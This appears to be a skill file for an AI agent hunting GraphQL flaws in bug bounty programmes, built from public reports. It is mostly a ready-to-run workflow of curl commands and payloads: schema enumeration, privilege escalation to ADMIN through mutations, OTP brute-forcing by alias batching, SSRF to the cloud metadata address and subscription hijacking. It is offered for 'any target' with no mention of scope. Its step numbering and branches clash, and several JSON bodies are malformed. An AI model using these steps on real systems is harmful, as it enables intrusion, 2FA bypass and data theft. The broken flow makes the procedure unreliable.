---
name: hunt-graphql
description: "Hunting skill for GraphQL vulnerabilities. Built from 26 public bug bounty reports covering IDOR via node()/GID, mutation IDOR including AI/LLM features, cross-tenant IDOR, SSRF via arguments, batching-DoS, query-cost bypass, SQLi via arguments, broken object-level authz, auth bypass via unscoped mutations, and PII exposure from missing field-level authz. Use when hunting GraphQL on any target."
sources: hackerone_public, github, gitlab_security
report_count: 26
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "Platform APIs (GitHub, Shopify, Stripe-tier) with GraphQL mutations interacting with REST resources"
  - "URL patterns: /graphql, /api/graphql, /v1/graphql, /gql, /graph, /internal/graphql"
  - "JavaScript source patterns containing \"query {\", \"mutation {\", __typename, apollo, ApolloClient"
  - "Content-Type: application/json POST requests with {\"query\": \"...\"} body"
requires:
  - "Target serves GraphQL endpoint reachable via HTTP/HTTPS"
  - "Authenticated session cookie ($SESSION_COOKIE) for privileged testing"
skip_if:
  - "Target is API-only (no HTML endpoints) or serves no GraphQL schema"
  - "All sensitive mutations enforce proper authorization across REST and GraphQL"
related_skills:
  - hunt-idor: "GraphQL node() and GID resolvers are IDOR primitives"
  - hunt-api-misconfig: "GraphQL mutations are mass-assignment surfaces"
  - hunt-business-logic: "Alias batching defeats per-request rate limits"
  - hunt-race-condition: "GraphQL batching enables single-packet race attacks"
  - hunt-csrf: "GraphQL mutations may bypass CSRF tokens"

## GRAPH

### 1. DISCOVER_ENDPOINT
type: probe
action: "Discover GraphQL endpoint via JS bundle scanning and common paths"
run: |
  grep -Eo '(graphql|mutation|subscription)\s+\w+\s*[\({]' $(find . -name '*.js' -o -name '*.bundle.js') 2>/dev/null
  for ep in /graphql /api/graphql /v1/graphql /gql /graph /internal/graphql; do
    curl -s -I "https://$TARGET$ep" && echo "FOUND: $ep"
  done
pass: "Endpoint identified at $ENDPOINT" → 2. CHECK_INTROSPECTION
fail: "No GraphQL endpoint found" → 5. NOT_VULNERABLE
note: "Replace $TARGET with target host, $ENDPOINT with discovered path"

### 2. CHECK_INTROSPECTION
type: probe
action: "Test GraphQL introspection and schema enumeration"
run: |
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer $SESSION_COOKIE" \
    -d '{"query":"{ __schema { queryType { name } } }"}' | jq .
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -d '{"query":"{ __typename }"}'
pass: "Introspection enabled or schema enumerable via field suggestions" → 3. MAP_SCHEMA
fail: "Introspection blocked and no field suggestions" → 4. BYPASS_INTROSPECTION
note: "Field suggestion: { unknownField } returning 'Did you mean...' confirms enumerable schema"

### 3. MAP_SCHEMA
type: detect
action: "Map full GraphQL schema to locate high-value mutations"
run: |
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer $SESSION_COOKIE" \
    -d '{"query":"{ __schema { types { name fields { name type { name kind } } } } }"}'
pass: "Schema mapped, privileged mutations identified" → 4. IDENTIFY_OVERLAP
fail: "Schema mapping failed" → 5. NOT_VULNERABLE

### 4. IDENTIFY_OVERLAP
type: detect
action: "Find resources modifiable via both REST and GraphQL"
run: |
  curl -s "https://$TARGET/api/v2/repos/ORG/REPO/teams" -H "Authorization: Bearer $SESSION_COOKIE"
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer $SESSION_COOKIE" \
    -d '{"query":"{ repository(id: "REPO_ID") { teams(first: 100) { edges { node { id name permissions } } } } }"}'
pass: "Dual-write surface detected" → 5. TEST_AUTHZ
fail: "No overlap found" → 6. TEST_IDOR

### 5. TEST_AUTHZ
type: probe
action: "Test authorization boundaries on identified mutations"
run: |
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer LOW_PRIV_TOKEN" \
    -d '{"query":"mutation { updateTeamsRepository(input: {repositoryId: "REPO_ID", teamId: "TEAM_ID", permission: ADMIN}) { clientMutationId } }"}'
pass: "Authz bypass confirmed" → 6. WRITE_FINDING
fail: "Authz enforced correctly" → 7. TEST_DESYNC

### 6. TEST_DESYNC
type: probe
action: "Test cross-API state desynchronization (REST revocation vs GraphQL re-grant)"
run: |
  curl -X DELETE "https://$TARGET/api/v2/repos/ORG/REPO/teams/TEAM_ID" \
    -H "Authorization: Bearer ADMIN_TOKEN"
    curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer ATTACKER_TOKEN" \
    -d '{"query":"mutation { updateTeamsRepository(input: {repositoryId: "REPO_ID", teamId: "TEAM_ID", permission: ADMIN}) { clientMutationId } }"}'
    curl -s "https://$TARGET/api/v2/repos/ORG/REPO/teams/TEAM_ID" \
    -H "Authorization: Bearer ADMIN_TOKEN"
pass: "Privilege persists after revocation (desync)" → 7. WRITE_FINDING
fail: "State synchronized correctly" → 8. TEST_IDOR

### 7. WRITE_FINDING
type: report
severity: High
title: "GraphQL AuthZ Bypass / Desync - {resource} via {mutation}"
evidence:
  - "Reproduction steps showing REST revocation and GraphQL re-grant"
  - "Proof that low-privilege user can invoke privileged mutation"
  - "Screenshot of GraphQL response confirming successful modification"
note: "Critical severity for persistence bugs, High for IDOR, Medium for PII exposure"

### 8. NOT_VULNERABLE
type: report
severity: none
action: "No GraphQL vulnerabilities identified. Document and move on."

## PAYLOADS

### Introspection Query
{ __schema { types { name fields { name type { name kind } } } } }

### Minimal Probe (bypass attempt)
{ __typename }

### Batch Amplification
[
  {"query": "{ user(id: 1) { email } }"},
  {"query": "{ user(id: 2) { email } }"},
  {"query": "{ user(id: 3) { email } }"}
]

### Alias Batching (OTP brute-force)
mutation {
  v1: verifyOtp(code:"000001"){token}
  v2: verifyOtp(code:"000002"){token}
  v3: verifyOtp(code:"000003"){token}
}

### SSRF via GraphQL Argument
query { allTicks(source:"http://169.254.169.254/latest/meta-data/") { ... } }

### Subscription Hijacking
subscription { messageAdded(channelId: "OTHER_USERS_CHANNEL") { content sender { email } } }

## VALIDATION

Before reporting, confirm ALL three:
1. Attacker can perform a concrete action (data access, privilege retention, resource modification) via GraphQL that should be blocked.
2. Victim loses a real security guarantee (confidentiality, access control integrity, audit trail) due to the vulnerability.
3. Reproduction sequence is deterministic and executable in under 10 minutes without timing-dependent luck.

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| AuthZ bypass on repository teams mutation | hunt-idor | Cross-tenant repository access via manipulated GID |
| Desync between REST and GraphQL team management | hunt-race-condition | Privilege persistence after role revocation |
| Alias batching OTP brute-force | hunt-business-logic | Defeat per-request rate limits and 2FA |
| GraphQL mutation bypasses CSRF token | hunt-csrf | State change without CSRF protection |
| PII exposure via User type query | hunt-api-misconfig | Mass disclosure of sensitive user data |

## REFERENCES

- HackerOne #489146: Confidential user-data exposure via GraphQL User type
- HackerOne #2218334: DestroyLlmConversation mutation IDOR (Copilot)
- HackerOne #2207248: BillingDocumentDownload cross-tenant IDOR (Shopify)
- HackerOne #481518: Rate-limit bypass via negative cost (Shopify)
- HackerOne #1066203: Cross-tenant IDOR via UpdateAtlasApplicationPerson (Stripe)
- HackerOne #1864188: SSRF in GraphQL allTicks query (EXNESS)
- HackerOne #2293642: GraphQL attribute-batching DoS (EXNESS)
- GitLab Advisory: Malicious-runner attach via runnerUpdate (CVE-2023-2478)
- AS Watson blog: Auth bypass via unrestricted createAdminUser mutation